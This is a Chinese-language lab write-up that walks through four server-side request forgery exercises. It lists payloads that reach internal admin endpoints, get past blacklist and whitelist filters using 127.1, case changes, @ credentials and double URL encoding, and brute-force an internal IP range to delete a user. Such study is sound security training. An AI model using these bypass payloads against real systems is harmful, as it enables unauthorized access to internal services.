# Server-side request forgery (SSRF)服务端请求伪造与黑名单绕过
## 关卡一：Basic SSRF against the local server
**目标**：删除carlos这个用户，后端有一个检查库存的功能，会向用户指定的URL发起请求
**攻击payload**:http://localhost/admin/delete?username=carlos
**原理**：1.抓包后找到stockApi参数
          2.修改参数为http://localhost/admin/delete?username=carlos
          3.让服务器自己访问自己，绕过外围防火墙【我自己内部自己还不能删除吗】
          4.F12发现innerHTML参数，会直接将源码返回页面

## 关卡二：SSRF with blacklist-based input filter【黑名单警告】
**目标**:在黑名单防护下删掉carlos
**攻击payload**:http://127.1/Admin/delete?username=carlos
**原理**：1.抓包stockApi参数
          2.修改参数http://127.1/Admin/delete?username=carlos
          3.127.1本地地址为127.0.0.1但是查询做了限制。改为127.1会自动填充【化个妆】
          4.Admin小写被限制替换为大写绕过限制

## 关卡三：SSRF with whitelist-based input filter【白名单绕过以及双重URL编码】
**目标**：删除用户carlos
**攻击payload**:http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos【编码过后】
                实际：http://localhost#@stock.welikeshop.net/admin/delete?username=carlos
**原理**：1.抓包stockApi后面跟着的就是白名单域名
          2.修改stockApi=http://localhost@stock.welikeshop.net/防火墙看到@后面的域名直接放行，但是底层客户端请求了localhost
            @前面代表用户凭证，后面是真实服务器地址
          3.我的目的是直接请求localhost所以增加#截断http://localhost#@stock.welikeshop.net/admin/delete?username=carlos
          4.防火墙拦截规则启动被拦截，进行编码#-->%23,依旧拦截二次编码%-->%25,加上端口80最终为http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos【你认识我，那我画个妆】

## 关卡四：Basic SSRF against another back-end system【内网扫描】
**目标**：删除carlos
**攻击payload**:http://192.168.0.189:8080/admin/delete?username=carlos
**原理**：1.抓包观察stockApi
          2.IP地址不知道，爆破http://192.168.0.1:8080/admin，在1的部分进行爆破
          3.1-255等待爆破完成,189显示200，说明是这个地址
          4.http://192.168.0.189:8080/admin/delete?username=carlos
